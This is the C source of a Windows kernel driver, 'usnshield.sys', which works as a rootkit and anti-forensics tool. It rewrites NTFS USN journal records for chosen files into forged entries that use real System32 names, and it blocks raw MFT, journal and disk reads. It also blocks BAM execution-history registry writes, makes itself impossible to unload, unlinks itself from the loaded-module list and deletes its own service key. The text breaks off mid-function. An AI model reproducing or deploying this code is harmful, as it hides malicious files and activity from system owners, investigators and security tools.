// language: C, file: usnshield.c, output: usnshield.sys, target: Windows 10/11 x64 (WDK 10.0.26100, zig cc)
// Legacy NTFS volume filter:
//  - post-filters FSCTL_READ_USN_JOURNAL, FSCTL_READ_UNPRIVILEGED_USN_JOURNAL,
//    FSCTL_ENUM_USN_DATA, FSCTL_READ_FILE_USN_DATA and blocks FSCTL_GET_NTFS_FILE_RECORD for
//    hidden records in place through locked MDLs / the buffered system buffer. Every dropped
//    parseable USN_RECORD_V2/V3 is overwritten by a same-length, same-version cover record that
//    preserves the record's USN/timestamp and uses a harvested benign System32 FRN/parent/name.
//    Record offsets, NextUsn/NextFrn headers and journal state stay untouched: cursor translation,
//    input patching and journal metadata writes do not exist.
//  - denies user-mode opens of the raw $Extend\$UsnJrnl:$J stream and raw volume/disk I/O.
//  - attaches new volumes / VSS snapshots immediately on volume-interface arrival (PnP) plus a
//    100 ms rescan, then synchronously force-closes pre-existing raw handles.
//  - stays loaded once finalized: DriverUnload is NULL until ARM_UNLOAD is accepted, FINALIZE
//    disarms it permanently, unlinks the module from PsLoadedModuleList, removes the DriverObject
//    and control device names, and deletes the service registry key when one was supplied to
//    DriverEntry. The now-unnamed device objects are kept alive by kernel references for dispatch.
//  - Journal is never disabled, cleared, truncated or deleted.

#if !defined(NTDDI_VERSION) || (NTDDI_VERSION < 0x0A000008)
#undef NTDDI_VERSION
#define NTDDI_VERSION 0x0A000008
#endif

#include <ntifs.h>
#include <ntddk.h>
#include "config.h"
#include "usn_ioctl.h"

// FSCTL codes are defined in winioctl.h/ntifs.h on current WDKs; keep numeric fallbacks so older
// header drops still compile. All three are FILE_DEVICE_FILE_SYSTEM (0x0009), FILE_ANY_ACCESS.
#ifndef FSCTL_READ_UNPRIVILEGED_USN_JOURNAL
#define FSCTL_READ_UNPRIVILEGED_USN_JOURNAL 0x000903ABu
#endif
#ifndef FSCTL_READ_FILE_USN_DATA
#define FSCTL_READ_FILE_USN_DATA 0x000900EBu
#endif
#ifndef FSCTL_GET_NTFS_FILE_RECORD
#define FSCTL_GET_NTFS_FILE_RECORD 0x00090068u
#endif
#ifndef STATUS_JOURNAL_ENTRY_DELETED
#define STATUS_JOURNAL_ENTRY_DELETED ((NTSTATUS)0xC00002CFL)
#endif

typedef usn_u64 u64;

// Nonpaged 65536-entry invariant-upcase table built once at DriverEntry (PASSIVE_LEVEL). The FSCTL
// completion and DPC/work-item paths run at IRQL <= DISPATCH_LEVEL, where the NLS routine
// RtlUpcaseUnicodeChar (annotated <= PASSIVE_LEVEL) must not be called.
static WCHAR* g_upcase_table;
static usn_u16 usn_driver_fold_unit(usn_u16 c) {
    return (usn_u16)g_upcase_table[c];
}
#define USN_FOLD_UNIT(c) usn_driver_fold_unit(c)
#include "usn_filter_core.h"

#if !defined(_AMD64_) && !defined(_M_AMD64)
#error "usnshield.sys targets x64 only"
#endif

#if (USN_FRN_SLOTS & (USN_FRN_SLOTS - 1u)) != 0 || USN_FRN_SLOTS < 64u
#error "USN_FRN_SLOTS must be a power of two >= 64"
#endif
#if (USN_NAME_SLOTS & (USN_NAME_SLOTS - 1u)) != 0 || USN_NAME_SLOTS < 64u
#error "USN_NAME_SLOTS must be a power of two >= 64"
#endif
#if USN_SUBSTR_SLOTS == 0u || USN_SUBSTR_MAX == 0u || USN_SUBSTR_MAX > 128u
#error "USN_SUBSTR_SLOTS/USN_SUBSTR_MAX out of range"
#endif
#if USN_PATH_SLOTS == 0u || USN_PATH_MAX < 16u || USN_PATH_MAX > 512u
#error "USN_PATH_SLOTS/USN_PATH_MAX out of range"
#endif
#if USN_AUTO_PATH_SLOTS == 0u || USN_PID_SLOTS < 64u || (USN_PID_SLOTS & (USN_PID_SLOTS - 1u)) != 0
#error "USN_AUTO_PATH_SLOTS/USN_PID_SLOTS out of range"
#endif

// Compiler-lowered aggregate zero/copy helpers. optnone keeps LLVM from folding the loops back
// into self-calls to memset/memcpy; this lets the driver link without the kernel CRT library.
#if defined(__clang__) || defined(__GNUC__)
#define USN_LIBC_FN __attribute__((optnone))
#else
#define USN_LIBC_FN
#endif

USN_LIBC_FN void* __cdecl memset(void* dst, int val, size_t size) {
    volatile unsigned char* p = (volatile unsigned char*)dst;
    while (size > 0) { *p++ = (unsigned char)val; size--; }
    return dst;
}

USN_LIBC_FN void* __cdecl memcpy(void* dst, const void* src, size_t size) {
    volatile unsigned char* d = (volatile unsigned char*)dst;
    const unsigned char* s = (const unsigned char*)src;
    while (size > 0) { *d++ = *s++; size--; }
    return dst;
}

USN_LIBC_FN void* __cdecl memmove(void* dst, const void* src, size_t size) {
    volatile unsigned char* d = (volatile unsigned char*)dst;
    const unsigned char* s = (const unsigned char*)src;
    if (d < s) {
        while (size > 0) { *d++ = *s++; size--; }
    } else {
        d += size;
        s += size;
        while (size > 0) { *--d = *--s; size--; }
    }
    return dst;
}

#define USN_FILTER_MAGIC 0x55534E46u  // 'USNF'
#define USN_FILTER_KIND_VOLUME 1u
#define USN_FILTER_KIND_RAW_DISK 2u

typedef struct _USN_STATE {
    KSPIN_LOCK Lock;              // protects the tables, learning and counters below
    u64* Frns;                    // open-addressed FRN set (0 = empty slot)
    u64* Names;                   // open-addressed name-hash set (0 = empty slot)
    u64 FrnTableUsed;
    u64 NameTableUsed;
    u64 FrnsRegistered;
    u64 FrnsLearned;
    u64 NamesRegistered;
    u64 BuffersScanned;
    u64 RecordsSeen;
    u64 RecordsDropped;
    u64 TableRejected;
    u64 SubstrRegistered;
    WCHAR Substrs[USN_SUBSTR_SLOTS][USN_SUBSTR_MAX + 1u]; // upcased UTF-16 needles
    ULONG SubstrLen[USN_SUBSTR_SLOTS];
    volatile LONG SubstrUsed;
    WCHAR PathRules[USN_PATH_SLOTS][USN_PATH_MAX + 1u]; // upcased device-path prefixes, trailing '\'
    ULONG PathLen[USN_PATH_SLOTS];
    volatile LONG PathUsed;
    WCHAR AutoPaths[USN_AUTO_PATH_SLOTS][USN_PATH_MAX + 1u]; // exact upcased image paths from lineage
    ULONG AutoPathLen[USN_AUTO_PATH_SLOTS];
    volatile LONG AutoPathUsed;
    volatile LONG TaintedPids[USN_PID_SLOTS]; // 0 = empty, else protected process id
    volatile LONG TaintCursor;
    volatile LONG64 AutoPathsRegistered;
    volatile LONG PolicyFlags;
    volatile LONG PnpEvents;
    volatile LONG FilterEnabled;
    volatile LONG Finalized;
    volatile LONG UnloadArmed;
    volatile LONG VolumesAttached;
    volatile LONG DisksAttached;
    volatile LONG64 RawJournalBlocked;
    volatile LONG64 RawDiskBlocked;
    volatile LONG64 RawVolumeBlocked;
    volatile LONG64 VolumeAdminBlocked;
    volatile LONG64 HandlesClosed;
    volatile LONG64 HandleSweeps;
    volatile LONG64 CursorRemaps;      // kept permanently 0: in-place substitution never remaps cursors
    volatile LONG64 RecordsRenumbered; // kept permanently 0: USNs/offsets are never rewritten
    volatile LONG64 CoverBytesWritten;
    volatile LONG64 PolicyHidden;
    volatile LONG64 RecordsSkipped;
    volatile LONG64 UnprivReadsFiltered;
    volatile LONG64 FileUsnReadsFiltered;
    volatile LONG64 MftRecordsBlocked;
    volatile LONG64 BamWritesBlocked;
    WCHAR ReapPaths[USN_REAP_SLOTS][USN_PATH_MAX + 1u]; // pending post-exit deletes (absolute NT paths)
    ULONG ReapLens[USN_REAP_SLOTS];
    ULONG ReapGen[USN_REAP_SLOTS];                     // bumped on insert; guards the clear race
    PDEVICE_OBJECT CtlDevice;
} USN_STATE;

typedef struct _USN_FILTER_EXT {
    ULONG Magic;
    ULONG Kind;                    // USN_FILTER_KIND_VOLUME or USN_FILTER_KIND_RAW_DISK
    PDEVICE_OBJECT LowerDevice;   // device below this filter in the volume/disk stack
    PDEVICE_OBJECT TargetDevice;  // named volume/disk device the filter is attached above
} USN_FILTER_EXT, *PUSN_FILTER_EXT;

#define USN_SCRUB_KIND_READ     1u
#define USN_SCRUB_KIND_UNPRIV   2u
#define USN_SCRUB_KIND_ENUM     3u
#define USN_SCRUB_KIND_FILE_USN 4u

typedef struct _USN_SCRUB_CTX {
    PMDL Mdl;
    ULONG OutLength;
    ULONG HeaderLen;              // 8 for READ/READ_UNPRIV/ENUM streams, 0 for READ_FILE_USN_DATA
    ULONG Kind;
} USN_SCRUB_CTX, *PUSN_SCRUB_CTX;

typedef struct _USN_MFT_CTX {
    PVOID SystemBuffer;
    ULONG OutputLength;
} USN_MFT_CTX, *PUSN_MFT_CTX;

// System handle snapshot structures for the pre-existing raw handle sweep. Layout matches
// SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX / SYSTEM_HANDLE_INFORMATION_EX on x64.
typedef struct _USN_SYSTEM_HANDLE_ENTRY {
    PVOID Object;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR HandleValue;
    ULONG GrantedAccess;
    USHORT CreatorBackTraceIndex;
    USHORT ObjectTypeIndex;
    ULONG HandleAttributes;
    ULONG Reserved;
} USN_SYSTEM_HANDLE_ENTRY;

typedef struct _USN_SYSTEM_HANDLE_INFO {
    ULONG_PTR NumberOfHandles;
    ULONG_PTR Reserved;
    USN_SYSTEM_HANDLE_ENTRY Handles[1];
} USN_SYSTEM_HANDLE_INFO;

NTSTATUS NTAPI ZwQuerySystemInformation(ULONG SystemInformationClass, PVOID SystemInformation,
                                        ULONG SystemInformationLength, PULONG ReturnLength);
#ifndef PROCESS_QUERY_LIMITED_INFORMATION
#define PROCESS_QUERY_LIMITED_INFORMATION 0x1000
#endif
NTSTATUS NTAPI ZwQueryInformationProcess(HANDLE ProcessHandle, ULONG ProcessInformationClass,
                                         PVOID ProcessInformation, ULONG ProcessInformationLength,
                                         PULONG ReturnLength);

static USN_STATE g_state;
static KMUTEX g_volume_mutex;
static usn_cover_template* g_cover_templates;
static volatile LONG g_cover_template_count;
static volatile LONG g_sweep_pending;
static volatile LONG g_sweep_busy;
static PDRIVER_OBJECT g_driver_object;
static PDEVICE_OBJECT g_filter_devices[USN_MAX_FILTER_DEVICES];
static ULONG g_filter_count;
static volatile LONG g_unloading;
#if USN_BAM_GUARD
static LARGE_INTEGER g_bam_cookie;
static volatile LONG g_bam_registered;
#endif

static VOID UsnDriverUnload(PDRIVER_OBJECT DriverObject);
static int usn_sweep_raw_handles(void);
static int usn_is_raw_journal_stream(PFILE_OBJECT fo);

#if USN_AUTO_RESCAN_MS > 0
static KTIMER g_rescan_timer;
static KDPC g_rescan_dpc;
static PIO_WORKITEM g_rescan_work;
static KEVENT g_rescan_done;
static volatile LONG g_rescan_busy;

static VOID UsnRescanWork(PDEVICE_OBJECT DeviceObject, PVOID Context);
static VOID UsnRescanDpc(PKDPC Dpc, PVOID Context, PVOID SystemArgument1, PVOID SystemArgument2);
#endif

#if USN_PNP_NOTIFY
static PVOID g_pnp_notification;
// GUID_DEVINTERFACE_VOLUME {53f5630d-b6bf-11d0-94f2-00a0c91efb8b}
static const GUID g_volume_interface_guid = {
    0x53f5630dUL, 0xb6bf, 0x11d0, { 0x94, 0xf2, 0x00, 0xa0, 0xc9, 0x1e, 0xfb, 0x8b }
};
static NTSTATUS UsnPnpNotify(PVOID NotificationStructure, PVOID Context);
#endif

// ---------------------------------------------------------------------------------------------
// Table helpers (callers hold g_state.Lock)

static inline u64 usn_mix64(u64 x) {
    x ^= x >> 30;
    x *= 0xBF58476D1CE4E5B9ULL;
    x ^= x >> 27;
    x *= 0x94D049BB133111EBULL;
    x ^= x >> 31;
    return x;
}

static inline u64 usn_name_key(u64 hash) {
    return hash == 0 ? 1ULL : hash;
}

static int frn_table_contains(const USN_STATE* st, u64 frn) {
    if (frn == 0 || st->FrnTableUsed == 0) return 0;
    ULONG mask = USN_FRN_SLOTS - 1u;
    ULONG idx = (ULONG)(usn_mix64(frn) & mask);
    for (ULONG probe = 0; probe < USN_FRN_SLOTS; ++probe) {
        u64 cur = st->Frns[idx];
        if (cur == 0) return 0;
        if (cur == frn) return 1;
        idx = (idx + 1u) & mask;
    }
    return 0;
}

// Returns 1 when the FRN was newly inserted, 0 when already present or the table is at its load cap.
static int frn_table_insert(USN_STATE* st, u64 frn, int registered) {
    if (frn == 0) return 0;
    ULONG mask = USN_FRN_SLOTS - 1u;
    ULONG idx = (ULONG)(usn_mix64(frn) & mask);
    for (ULONG probe = 0; probe < USN_FRN_SLOTS; ++probe) {
        u64 cur = st->Frns[idx];
        if (cur == frn) return 0;
        if (cur == 0) {
            if (st->FrnTableUsed * 4ULL >= (u64)USN_FRN_SLOTS * 3ULL) {
                st->TableRejected++;
                return 0;
            }
            st->Frns[idx] = frn;
            st->FrnTableUsed++;
            if (registered) st->FrnsRegistered++;
            else st->FrnsLearned++;
            return 1;
        }
        idx = (idx + 1u) & mask;
    }
    st->TableRejected++;
    return 0;
}

static int name_table_contains(const USN_STATE* st, u64 raw_hash) {
    if (st->NameTableUsed == 0) return 0;
    u64 key = usn_name_key(raw_hash);
    ULONG mask = USN_NAME_SLOTS - 1u;
    ULONG idx = (ULONG)(usn_mix64(key) & mask);
    for (ULONG probe = 0; probe < USN_NAME_SLOTS; ++probe) {
        u64 cur = st->Names[idx];
        if (cur == 0) return 0;
        if (cur == key) return 1;
        idx = (idx + 1u) & mask;
    }
    return 0;
}

static int name_table_insert(USN_STATE* st, u64 raw_hash, int registered) {
    u64 key = usn_name_key(raw_hash);
    ULONG mask = USN_NAME_SLOTS - 1u;
    ULONG idx = (ULONG)(usn_mix64(key) & mask);
    for (ULONG probe = 0; probe < USN_NAME_SLOTS; ++probe) {
        u64 cur = st->Names[idx];
        if (cur == key) return 0;
        if (cur == 0) {
            if (st->NameTableUsed * 4ULL >= (u64)USN_NAME_SLOTS * 3ULL) {
                st->TableRejected++;
                return 0;
            }
            st->Names[idx] = key;
            st->NameTableUsed++;
            if (registered) st->NamesRegistered++;
            return 1;
        }
        idx = (idx + 1u) & mask;
    }
    st->TableRejected++;
    return 0;
}

// Substring rule table (guarded by g_state.Lock). Needles are stored invariant-upcased; matching
// folds each candidate basename code unit with RtlUpcaseUnicodeChar as well.
static int substr_insert(USN_STATE* st, const usn_u16* text, ULONG chars) {
    if (chars == 0 || chars > USN_SUBSTR_MAX) return 0;
    WCHAR folded[USN_SUBSTR_MAX];
    for (ULONG i = 0; i < chars; ++i) folded[i] = (WCHAR)usn_fold_unit((usn_u16)text[i]);
    LONG used = st->SubstrUsed;
    for (LONG i = 0; i < used; ++i) {
        if (st->SubstrLen[i] != chars) continue;
        ULONG j = 0;
        while (j < chars && st->Substrs[i][j] == folded[j]) ++j;
        if (j == chars) return 0; // already present
    }
    if (used >= (LONG)USN_SUBSTR_SLOTS) {
        st->TableRejected++;
        return 0;
    }
    for (ULONG i = 0; i < chars; ++i) st->Substrs[used][i] = folded[i];
    st->Substrs[used][chars] = L'\0';
    st->SubstrLen[used] = chars;
    st->SubstrUsed = used + 1;
    st->SubstrRegistered++;
    return 1;
}

static int substr_match(const USN_STATE* st, const usn_u16* name, usn_u16 byte_length) {
    LONG used = st->SubstrUsed;
    for (LONG i = 0; i < used; ++i) {
        if (usn_name_contains_folded(name, byte_length, (const usn_u16*)st->Substrs[i],
                                     (usn_u32)st->SubstrLen[i])) {
            return 1;
        }
    }
    return 0;
}

// Drop predicate invoked by usn_scrub_records for every parseable record. Runs at <= DISPATCH_LEVEL:
// no allocations, no paged code. The spinlock covers one lookup/insert pair at a time.
static int usn_should_drop(void* context, const usn_record_view* v) {
    USN_STATE* st = (USN_STATE*)context;
    if ((st->PolicyFlags & USN_POLICY_HIDE_ALL) != 0) {
        InterlockedIncrement64(&st->PolicyHidden);
        return 1;
    }
    u64 name_hash = 0;
    if (v->file_name_length >= 2u) name_hash = usn_hash_name(v->file_name, v->file_name_length);
    int non_ascii = (st->PolicyFlags & USN_POLICY_DROP_UNICODE) != 0 &&
                    v->file_name_length >= 2u &&
                    usn_name_has_non_ascii(v->file_name, v->file_name_length);

    KIRQL irql;
    int drop = 0;
    KeAcquireSpinLock(&st->Lock, &irql);
    if (v->frn != 0 && frn_table_contains(st, v->frn)) {
        drop = 1;
    } else if (v->parent_frn != 0 && frn_table_contains(st, v->parent_frn)) {
        // Protected directory subtree: drop the child and learn its FRN so its descendants follow.
        frn_table_insert(st, v->frn, 0);
        drop = 1;
    } else if (name_hash != 0 && name_table_contains(st, name_hash)) {
        frn_table_insert(st, v->frn, 0);
        drop = 1;
    } else if (non_ascii ||
               (st->SubstrUsed != 0 && v->file_name_length >= 2u &&
                substr_match(st, v->file_name, v->file_name_length))) {
        // Unicode bypass names and substring markers: drop and learn the FRN so the same item's
        // other journal records (rename/close) are hidden too.
        frn_table_insert(st, v->frn, 0);
        drop = 1;
    }
    KeReleaseSpinLock(&st->Lock, irql);
    return drop;
}

// Read-only match for raw MFT FILE records (FSCTL_GET_NTFS_FILE_RECORD). Does not learn FRNs.
// USN_POLICY_HIDE_ALL is enforced earlier in UsnFilterMftRecord (all MFT reads denied); this
// predicate denies a post-completion record when it references a protected FRN, protected parent
// subtree, protected basename, non-ASCII basename under DROP_UNICODE, or a substring rule.
static int usn_mft_match(void* context, const usn_record_view* v) {
    USN_STATE* st = (USN_STATE*)context;
    u64 name_hash = 0;
    if (v->file_name_length >= 2u) name_hash = usn_hash_name(v->file_name, v->file_name_length);
    int non_ascii = (st->PolicyFlags & USN_POLICY_DROP_UNICODE) != 0 &&
                    v->file_name_length >= 2u &&
                    usn_name_has_non_ascii(v->file_name, v->file_name_length);
    KIRQL irql;
    int hit = 0;
    KeAcquireSpinLock(&st->Lock, &irql);
    if (v->frn != 0 && frn_table_contains(st, v->frn)) hit = 1;
    else if (v->parent_frn != 0 && frn_table_contains(st, v->parent_frn)) hit = 1;
    else if (name_hash != 0 && name_table_contains(st, name_hash)) hit = 1;
    else if (non_ascii ||
             (st->SubstrUsed != 0 && v->file_name_length >= 2u &&
              substr_match(st, v->file_name, v->file_name_length))) hit = 1;
    KeReleaseSpinLock(&st->Lock, irql);
    return hit;
}

static int usn_frn_is_hidden_direct(u64 frn) {
    if (frn == 0) return 0;
    KIRQL irql;
    KeAcquireSpinLock(&g_state.Lock, &irql);
    int hit = frn_table_contains(&g_state, frn);
    KeReleaseSpinLock(&g_state.Lock, irql);
    return hit;
}

#if USN_BAM_GUARD
// Case-insensitive folded search for an invariant-upcase ASCII needle inside a counted WCHAR string.
static int usn_wide_contains_upper_ci(const WCHAR* s, ULONG chars, const WCHAR* upper_needle) {
    ULONG nlen = 0;
    while (upper_needle[nlen] != L'\0') ++nlen;
    if (nlen == 0 || chars < nlen) return 0;
    for (ULONG i = 0; i + nlen <= chars; ++i) {
        ULONG j = 0;
        while (j < nlen && (WCHAR)usn_fold_unit((usn_u16)s[i + j]) == upper_needle[j]) ++j;
        if (j == nlen) return 1;
    }
    return 0;
}

// Canonical key path marker for BAM per-user settings (case-insensitive, upcased).
static const WCHAR g_bam_key_marker[] = L"\\SERVICES\\BAM\\STATE\\USERSETTINGS\\";

// Path-prefix rule table (guarded by g_state.Lock). Prefixes are device paths folded to invariant
// upcase and always end in '\', so a rule matches every BAM value name under that directory.
static int path_rule_insert(USN_STATE* st, const usn_u16* text, ULONG chars) {
    if (chars == 0 || chars > USN_PATH_MAX) return 0;
    WCHAR folded[USN_PATH_MAX + 1u];
    for (ULONG i = 0; i < chars; ++i) {
        WCHAR c = (WCHAR)usn_fold_unit((usn_u16)text[i]);
        if (c == L'/') c = L'\\';
        folded[i] = c;
    }
    if (folded[chars - 1u] != L'\\') {
        if (chars >= USN_PATH_MAX) return 0;
        folded[chars++] = L'\\';
    }
    if (chars < 4u || folded[0] != L'\\') return 0;
    LONG used = st->PathUsed;
    for (LONG i = 0; i < used; ++i) {
        if (st->PathLen[i] != chars) continue;
        ULONG j = 0;
        while (j < chars && st->PathRules[i][j] == folded[j]) ++j;
        if (j == chars) return 0; // already present
    }
    if (used >= (LONG)USN_PATH_SLOTS) {
        st->TableRejected++;
        return 0;
    }
    for (ULONG i = 0; i < chars; ++i) st->PathRules[used][i] = folded[i];
    st->PathRules[used][chars] = L'\0';
    st->PathLen[used] = chars;
    st->PathUsed = used + 1;
    return 1;
}

static int path_rule_match(const USN_STATE* st, const WCHAR* name, ULONG chars) {
    LONG used = st->PathUsed;
    for (LONG i = 0; i < used; ++i) {
        if (usn_prefix_match_folded((const usn_u16*)name, (usn_u32)chars,
                                    (const usn_u16*)st->PathRules[i], (usn_u32)st->PathLen[i])) {
            return 1;
        }
    }
    return 0;
}

// Exact folded image-path table filled by the lineage guard (guarded by g_state.Lock).
static int auto_path_insert(USN_STATE* st, const WCHAR* folded, ULONG chars) {
    if (chars == 0 || chars > USN_PATH_MAX) return 0;
    for (LONG i = 0; i < st->AutoPathUsed; ++i) {
        if (st->AutoPathLen[i] != chars) continue;
        ULONG j = 0;
        while (j < chars && st->AutoPaths[i][j] == folded[j]) ++j;
        if (j == chars) return 0; // already present
    }
    LONG used = st->AutoPathUsed;
    if (used >= (LONG)USN_AUTO_PATH_SLOTS) {
        st->TableRejected++;
        return 0;
    }
    for (ULONG i = 0; i < chars; ++i) st->AutoPaths[used][i] = folded[i];
    st->AutoPaths[used][chars] = L'\0';
    st->AutoPathLen[used] = chars;
    st->AutoPathUsed = used + 1;
    st->AutoPathsRegistered++;
    return 1;
}

static int auto_path_match(const USN_STATE* st, const WCHAR* name, ULONG chars) {
    for (LONG i = 0; i < st->AutoPathUsed; ++i) {
        if (st->AutoPathLen[i] != chars) continue;
        ULONG j = 0;
        while (j < chars && usn_fold_unit((usn_u16)name[j]) == st->AutoPaths[i][j]) ++j;
        if (j == chars) return 1;
    }
    return 0;
}

static int tainted_pid_contains(const USN_STATE* st, HANDLE pid) {
    LONG v = (LONG)(ULONG_PTR)pid;
    if (v <= 0) return 0;
    for (ULONG i = 0; i < USN_PID_SLOTS; ++i) {
        if (st->TaintedPids[i] == v) return 1;
    }
    return 0;
}

// The table is a set: the process-exit notify erases dead PIDs, so slots are reused by living
// protected processes. The cursor ring is only the fallback when the table is momentarily full.
static void tainted_pid_insert(USN_STATE* st, HANDLE pid) {
    LONG v = (LONG)(ULONG_PTR)pid;
    if (v <= 0 || tainted_pid_contains(st, pid)) return;
    LONG start = st->TaintCursor;
    if (start < 0 || start >= (LONG)USN_PID_SLOTS) start = 0;
    for (ULONG probe = 0; probe < USN_PID_SLOTS; ++probe) {
        LONG idx = (start + (LONG)probe) % (LONG)USN_PID_SLOTS;
        if (st->TaintedPids[idx] == 0) {
            st->TaintedPids[idx] = v;
            st->TaintCursor = (idx + 1) % (LONG)USN_PID_SLOTS;
            return;
        }
    }
    st->TaintedPids[start] = v;
    st->TaintCursor = (start + 1) % (LONG)USN_PID_SLOTS;
}

static void tainted_pid_erase(USN_STATE* st, HANDLE pid) {
    LONG v = (LONG)(ULONG_PTR)pid;
    if (v <= 0) return;
    for (ULONG i = 0; i < USN_PID_SLOTS; ++i) {
        if (st->TaintedPids[i] == v) {
            st->TaintedPids[i] = 0;
            return;
        }
    }
}

// Basename policy shared by the BAM value-name match and the lineage guard: folded FNV-1a name
// hash against the name table, then substring rules. Caller holds g_state.Lock.
static int bam_name_rules_locked(const USN_STATE* st, const usn_u16* base, usn_u16 byte_length, u64 hash) {
    if (st->NameTableUsed != 0 && name_table_contains(st, hash)) return 1;
    if (st->SubstrUsed != 0 && substr_match(st, base, byte_length)) return 1;
    return 0;
}

// Value names are device paths (\Device\HarddiskVolumeN\...\name.exe); match the full path against
// directory-prefix rules and lineage auto-paths, then the basename against the registered name-hash
// and substring tables.
static int usn_bam_value_matches(const UNICODE_STRING* value_name) {
    if (value_name == NULL || value_name->Buffer == NULL || value_name->Length < 2) return 0;
    ULONG chars = (ULONG)(value_name->Length / sizeof(WCHAR));
    const WCHAR* base = value_name->Buffer;
    for (ULONG i = 0; i < chars; ++i) {
        if (value_name->Buffer[i] == L'\\') base = value_name->Buffer + i + 1;
    }
    ULONG base_chars = (ULONG)((value_name->Buffer + chars) - base);
    if (base_chars == 0 || base_chars > 0x7FFFu) return 0;
    usn_u16 byte_length = (usn_u16)(base_chars * 2u);
    u64 hash = usn_hash_name((const usn_u16*)base, byte_length);
    int hit = 0;
    KIRQL irql;
    KeAcquireSpinLock(&g_state.Lock, &irql);
    if (g_state.PathUsed != 0 && path_rule_match(&g_state, value_name->Buffer, chars)) hit = 1;
    else if (g_state.AutoPathUsed != 0 && auto_path_match(&g_state, value_name->Buffer, chars)) hit = 1;
    else if (g_state.NameTableUsed != 0 || g_state.SubstrUsed != 0)
        hit = bam_name_rules_locked(&g_state, (const usn_u16*)base, byte_length, hash);
    KeReleaseSpinLock(&g_state.Lock, irql);
    return hit;
}

#if USN_BAM_LINEAGE
// Folded \SystemRoot target resolved once at DriverEntry (e.g. \DEVICE\HARDDISKVOLUME3\WINDOWS).
static WCHAR g_sysroot_target[USN_PATH_MAX + 1u];
static ULONG g_sysroot_len;
// Folded targets of the 26 DOS drive-letter symbolic links (\??\A: .. \??\Z:), queried once at
// DriverEntry so an image-notify path like \??\C:\Games\... folds to \DEVICE\HARDDISKVOLUME3\GAMES\...
// without per-notification registry I/O. Empty length = drive not mounted.
static WCHAR g_drive_targets[26][USN_PATH_MAX + 1u];
static usn_u32 g_drive_lens[26];
static volatile LONG g_lineage_registered;
static volatile LONG g_proc_notify_registered;

static void usn_init_drive_aliases(void) {
    for (ULONG d = 0; d < 26u; ++d) {
        WCHAR link_name[8] = { L'\\', L'?', L'?', L'\\', (WCHAR)(L'A' + d), L':', 0, 0 };
        UNICODE_STRING link;
        RtlInitUnicodeString(&link, link_name);
        OBJECT_ATTRIBUTES oa;
        InitializeObjectAttributes(&oa, &link, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
        HANDLE h = NULL;
        if (!NT_SUCCESS(ZwOpenSymbolicLinkObject(&h, SYMBOLIC_LINK_QUERY, &oa)) || h == NULL) continue;
        WCHAR buf[USN_PATH_MAX + 1u];
        UNICODE_STRING out;
        out.Buffer = buf;
        out.Length = 0;
        out.MaximumLength = (USHORT)sizeof(buf);
        ULONG ret = 0;
        if (NT_SUCCESS(ZwQuerySymbolicLinkObject(h, &out, &ret)) && out.Length >= 2 &&
            (out.Length & 1u) == 0) {
            ULONG chars = out.Length / sizeof(WCHAR);
            if (chars <= USN_PATH_MAX) {
                while (chars > 0 && buf[chars - 1u] == L'\\') --chars;
                for (ULONG i = 0; i < chars; ++i)
                    g_drive_targets[d][i] = (WCHAR)usn_fold_unit((usn_u16)buf[i]);
                g_drive_targets[d][chars] = L'\0';
                g_drive_lens[d] = chars;
            }
        }
        ZwClose(h);
    }
}

static void usn_init_systemroot_target(void) {
    UNICODE_STRING link;
    RtlInitUnicodeString(&link, L"\\SystemRoot");
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &link, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL;
    if (!NT_SUCCESS(ZwOpenSymbolicLinkObject(&h, SYMBOLIC_LINK_QUERY, &oa)) || h == NULL) return;
    WCHAR buf[USN_PATH_MAX + 1u];
    UNICODE_STRING out;
    out.Buffer = buf;
    out.Length = 0;
    out.MaximumLength = (USHORT)sizeof(buf);
    ULONG ret = 0;
    if (NT_SUCCESS(ZwQuerySymbolicLinkObject(h, &out, &ret)) && out.Length >= 2) {
        ULONG chars = out.Length / sizeof(WCHAR);
        if (chars > USN_PATH_MAX) chars = USN_PATH_MAX;
        while (chars > 0 && buf[chars - 1] == L'\\') --chars;
        for (ULONG i = 0; i < chars; ++i) g_sysroot_target[i] = (WCHAR)usn_fold_unit((usn_u16)buf[i]);
        g_sysroot_target[chars] = L'\0';
        g_sysroot_len = chars;
    }
    ZwClose(h);
}

// Normalize an image-notify path (\??\C:\..., \SystemRoot\..., \Device\...) to a folded
// \DEVICE\HARDDISKVOLUME<N>\... path. Returns the character count, or 0 if not representable.
static ULONG usn_normalize_image_path(const UNICODE_STRING* in, WCHAR* out) {
    if (in == NULL || in->Buffer == NULL || in->Length < 8) return 0;
    ULONG chars = (ULONG)(in->Length / sizeof(WCHAR));
    const WCHAR* p = in->Buffer;
    if (chars >= 4 && p[0] == L'\\' && p[1] == L'?' && p[2] == L'?' && p[3] == L'\\') {
        p += 4;
        chars -= 4;
    }
    // DOS drive path (C:\... or \??\C:\...): resolve through the DriverEntry alias cache.
    if (chars >= 3u && ((p[0] >= L'A' && p[0] <= L'Z') || (p[0] >= L'a' && p[0] <= L'z')) &&
        p[1] == L':' && (p[2] == L'\\' || p[2] == L'/')) {
        const usn_u16* target_ptrs[26];
        for (ULONG d = 0; d < 26u; ++d)
            target_ptrs[d] = g_drive_lens[d] != 0 ? (const usn_u16*)g_drive_targets[d] : NULL;
        usn_u32 out_chars = 0;
        if (usn_drive_alias_resolve((const usn_u16*)p, (usn_u32)chars, target_ptrs, g_drive_lens,
                                    (usn_u16*)out, (usn_u32)USN_PATH_MAX + 1u, &out_chars))
            return (ULONG)out_chars;
        return 0;
    }
    static const usn_u16 k_sysroot[] = { '\\','S','Y','S','T','E','M','R','O','O','T','\\' };
    static const usn_u16 k_device[] = { '\\','D','E','V','I','C','E','\\' };
    if (usn_prefix_match_folded((const usn_u16*)p, (usn_u32)chars, k_sysroot, 12u)) {
        if (g_sysroot_len == 0) return 0;
        const WCHAR* rest = p + 12;
        ULONG rest_chars = chars - 12u;
        if (rest_chars == 0 || g_sysroot_len + 1u + rest_chars > USN_PATH_MAX) return 0;
        for (ULONG i = 0; i < g_sysroot_len; ++i) out[i] = g_sysroot_target[i];
        out[g_sysroot_len] = L'\\';
        for (ULONG i = 0; i < rest_chars; ++i)
            out[g_sysroot_len + 1u + i] = (WCHAR)usn_fold_unit((usn_u16)rest[i]);
        return g_sysroot_len + 1u + rest_chars;
    }
